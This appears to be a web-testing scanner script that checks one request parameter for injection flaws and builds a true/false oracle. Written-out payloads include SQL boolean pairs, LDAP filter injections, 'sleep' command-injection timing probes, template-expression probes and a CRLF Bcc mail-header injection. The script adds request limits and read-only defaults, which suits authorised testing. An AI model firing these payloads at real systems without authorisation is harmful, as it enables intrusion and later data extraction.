// Check-vs-use transform of one insertion point: measures what the application does to a value
// between check and use, derives a true/false oracle pair with both controls, and prints one
// verdict line: confirmed, not_shown or open. base_input: point=<id> (optional if the request has
// one insertion point), optional allow-write=1 (never writes otherwise), hdr=Name: value.
fn queue_requests(target, wordlists) {
    let lines = atk_lines(target.base_input);
    let req0 = atk_apply_hdrs(target.req, lines);
    let method = atk_req_method(req0);
    if !atk_read_ok(req0, lines) && !atk_has(lines, "allow-write") {
        throw "check-use: " + method + " would change state; only GET, HEAD and OPTIONS are sent unless base_input has allow-write=1";
    }
    let point = atk_point(req0, lines);
    let kind_hint = atk_opt(lines, "kind", "auto");
    let value = atk_point_value(req0, point);
    if value == () { throw "check-use: point " + point + " has no value"; }
    if point != "" && atk_whole_doc(value) {
        print(json_encode(#{ verdict: "open", reason: "point " + point + " is the whole GraphQL document; pick an argument point from fuzz-params list (ids like ...>graphql:/field/arg)", sent: 0, unsent: [], next: atk_next("fuzz-params", "list") }));
        return;
    }
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 1, max_retries_per_request: 0, timeout: 40 });
    engine.set_state("sent", 0);
    let max = 36;

    let b1 = atk_send(engine, req0, "baseline");
    let b2 = atk_send(engine, req0, "baseline");
    if b1.status == 0 || b2.status == 0 {
        return finish("open", engine, "no response from the endpoint", [], ());
    }
    if atk_block(http_body(b1.response)) {
        return finish("open", engine, "baseline is a filter block page", [], ());
    }
    if !same_baseline(b1, b2) {
        return finish("open", engine, "baseline differs between two identical requests", [], ());
    }

    // 1. Reflection and transformation of a harmless marker.
    let marker = "q" + randstr(5, false) + "z";
    let base_body = http_body(b1.response);
    let m = atk_send(engine, http_insert(req0, point, value + marker), "marker");
    let reflected = http_body(m.response).contains(marker);
    let check_forms = [
        ["quote", "'", "html quote"],
        ["double", "\"", "html quote"],
        ["backslash", "\\", "escape"],
        ["lt", "<", "html escape"],
        ["template", "{{7*7}}", "template"],
        ["expression", "${7*7}", "expression"]
    ];
    let found = "";
    let found_kind = "";
    let quote_break = false;
    let unsent = [];
    for f in check_forms {
        if !atk_budget(engine, max) { unsent.push(f[0]); continue; }
        let r = atk_send(engine, http_insert(req0, point, value + f[1]), f[0]);
        let body = http_body(r.response);
        if f[0] == "quote" && b1.status < 500 && r.status >= 500 { quote_break = true; }
        let hit = false;
        // Output encoding (&#39;, &quot;, &lt;, JSON \" escapes) is safe, not a finding.
        if f[0] == "template" && body.contains("49") && !base_body.contains("49") && !body.contains("{{7*7}}") { hit = true; }
        if f[0] == "expression" && body.contains("49") && !base_body.contains("49") && !body.contains("${7*7}") { hit = true; }
        if hit {
            if atk_budget(engine, max) {
                let r2 = atk_send(engine, http_insert(req0, point, value + f[1]), f[0] + " confirm");
                let body2 = http_body(r2.response);
                if atk_plain(body, value + f[1], value) == atk_plain(body2, value + f[1], value) {
                    found = f[2];
                    found_kind = f[0];
                    break;
                }
            } else { unsent.push(f[0]); }
        }
    }

    // 2. True/false pairs. Two different tautologies must give the same answer and the negation
    // a different one, twice. Pair forms are AND/negation only, never OR-widening forms.
    let oracle = ();
    let proven = "";
    let true_pay = "' AND (1=1) AND '1'='1";
    let false_pay = "' AND NOT (1=1) AND '1'='1";

    if atk_budget(engine, max) {
        if pair(engine, req0, point, value,
                value + "' AND (1=1) AND '1'='1",
                value + "' AND (2=2) AND '1'='1",
                value + "' AND NOT (1=1) AND '1'='1", max) {
            oracle = #{
                mode: "sql_boolean",
                "true": "' AND ({expr}) AND '1'='1",
                "false": "' AND NOT ({expr}) AND '1'='1"
            };
            proven = "sql";
        }
    } else { unsent.push("sql pair"); }

    // LDAP filter context: two extra attributes must both match the same object while a
    // nonexistent value matches none.
    if oracle == () && proven == "" && atk_budget(engine, max) {
        let base = value;
        if base == "" { base = atk_word(7); }
        let nope = atk_word(10);
        if pair(engine, req0, point, base,
                base + "*)(uid=*",
                base + "*)(cn=*",
                base + "*)(uid=" + nope, max) {
            proven = "ldap";
        }
    }

    // Command execution: two different separators with a short sleep must both be slow while a
    // zero-sleep control stays fast.
    if oracle == () && proven == "" && atk_budget(engine, max) {
        if timing_pair(engine, req0, point, value, b1.time, max) {
            proven = "command";
        }
    }

    let verdict = "not_shown";
    let reason = "no transformation or boolean oracle difference was reproduced";
    let next = atk_next("fuzz-params", "list");
    if oracle != () {
        verdict = "confirmed";
        reason = "true/false oracle reproduced twice";
        next = atk_next_with("oracle", "point=" + point + "\ntrue=" + oracle["true"] + "\nfalse=" + oracle["false"] + "\nmode=exists\nexpr=1=1", #{});
    } else if proven != "" {
        verdict = "confirmed";
        reason = proven + " proof pair reproduced twice";
        if proven == "sql" {
            next = atk_next("oracle", "point=" + point + "\ntrue=' AND ({expr}) AND '1'='1\nfalse=' AND NOT ({expr}) AND '1'='1\nmode=exists\nexpr=1=1");
        }
    } else if found != "" {
        verdict = "confirmed";
        reason = "transform reproduced twice: " + found;
        next = atk_next("oracle", "point=" + point + "\ntrue=" + true_pay + "\nfalse=" + false_pay + "\nmode=exists\nexpr=1=1");
    } else if quote_break {
        verdict = "open";
        reason = "quote changes the answer (possible XPath/quote break); OR-widening forms not sent";
    } else {
        // Mail header fields: CRLF accepted while an invalid address is refused cannot be proven
        // in-band; report open so the agent checks the mailbox/OAST instead of calling it clean.
        if point.to_lower().contains("mail") && atk_budget(engine, max) {
            let bad = atk_send(engine, http_insert(req0, point, "noat" + randstr(8, false)), "mail invalid");
            let crlf = atk_send(engine, http_insert(req0, point, value + "\r\nBcc: " + atk_word(8) + "@" + atk_word(8) + ".com"), "mail crlf");
            if bad.status >= 400 && crlf.status < 400 && crlf.status != bad.status && !atk_block(http_body(crlf.response)) {
                verdict = "open";
                reason = "CRLF value accepted; verify delivery via mailbox/OAST";
            }
        }
    }
    if verdict == "not_shown" && reflected && found == "" && oracle == () && proven == "" {
        reason = "marker reflected unchanged; no quote, escape, template or oracle form differed";
    }
    print(json_encode(#{
        verdict: verdict,
        reason: reason,
        kind: found_kind,
        kind_hint: kind_hint,
        reflected: reflected,
        oracle: oracle,
        sent: engine.state("sent"),
        max_sent: max,
        unsent: unsent,
        next: next
    }));
    print(json_encode(#{
        verdict: verdict,
        reason: atk_short(reason, 28),
        sent: engine.state("sent"),
        unsent: unsent,
        next: next
    }));
}

fn handle_response(req, interesting) {}

fn same_baseline(a, b) {
    if a.status != b.status { return false; }
    let x = regex_replace_all("[0-9]+(?:\\.[0-9]+)?", http_body(a.response), "~");
    let y = regex_replace_all("[0-9]+(?:\\.[0-9]+)?", http_body(b.response), "~");
    x == y
}

fn send_pair(engine, req0, point, payload, label) {
    atk_send(engine, http_insert(req0, point, payload), label)
}

fn sig(r, written, base) {
    `${r.status}|` + atk_plain(http_body(r.response), written, base)
}

fn pair(engine, req0, point, base, t1p, t2p, fp, max) {
    if engine.state("sent") + 4 > max { return false; }
    let t1 = send_pair(engine, req0, point, t1p, "pair true 1");
    let t2 = send_pair(engine, req0, point, t2p, "pair true 2");
    let f1 = send_pair(engine, req0, point, fp, "pair false");
    if t1.status == 0 || t2.status == 0 || f1.status == 0 { return false; }
    if t1.status >= 500 || t2.status >= 500 || f1.status >= 500 { return false; }
    if atk_block(http_body(t1.response)) || atk_block(http_body(t2.response)) || atk_block(http_body(f1.response)) { return false; }
    let s1 = sig(t1, t1p, base);
    let s2 = sig(t2, t2p, base);
    let sf = sig(f1, fp, base);
    if s1 != s2 || s1 == sf { return false; }
    if engine.state("sent") + 2 > max { return false; }
    let r1 = send_pair(engine, req0, point, t1p, "pair true repeat");
    let rf = send_pair(engine, req0, point, fp, "pair false repeat");
    if r1.status == 0 || rf.status == 0 { return false; }
    return sig(r1, t1p, base) == s1 && sig(rf, fp, base) == sf && s1 != sf;
}

fn timing_pair(engine, req0, point, value, base_time, max) {
    if engine.state("sent") + 3 > max { return false; }
    let t1 = atk_send(engine, http_insert(req0, point, value + "; sleep 1;"), "timing sleep 1 a");
    let t2 = atk_send(engine, http_insert(req0, point, value + " && sleep 1"), "timing sleep 1 b");
    let f1 = atk_send(engine, http_insert(req0, point, value + "; sleep 0;"), "timing sleep 0");
    if t1.status == 0 || t2.status == 0 || f1.status == 0 { return false; }
    if atk_block(http_body(t1.response)) || atk_block(http_body(t2.response)) || atk_block(http_body(f1.response)) { return false; }
    let slow = base_time + 600000;
    let fast = base_time + 450000;
    return t1.time > slow && t2.time > slow && f1.time < fast;
}

fn finish(verdict, engine, reason, unsent, extra) {
    let next = atk_next("fuzz-params", "list");
    print(json_encode(#{
        verdict: verdict,
        reason: reason,
        sent: engine.state("sent"),
        unsent: unsent,
        next: next
    }));
    print(json_encode(#{
        verdict: verdict,
        reason: atk_short(reason, 28),
        sent: engine.state("sent"),
        unsent: unsent,
        next: next
    }));
}
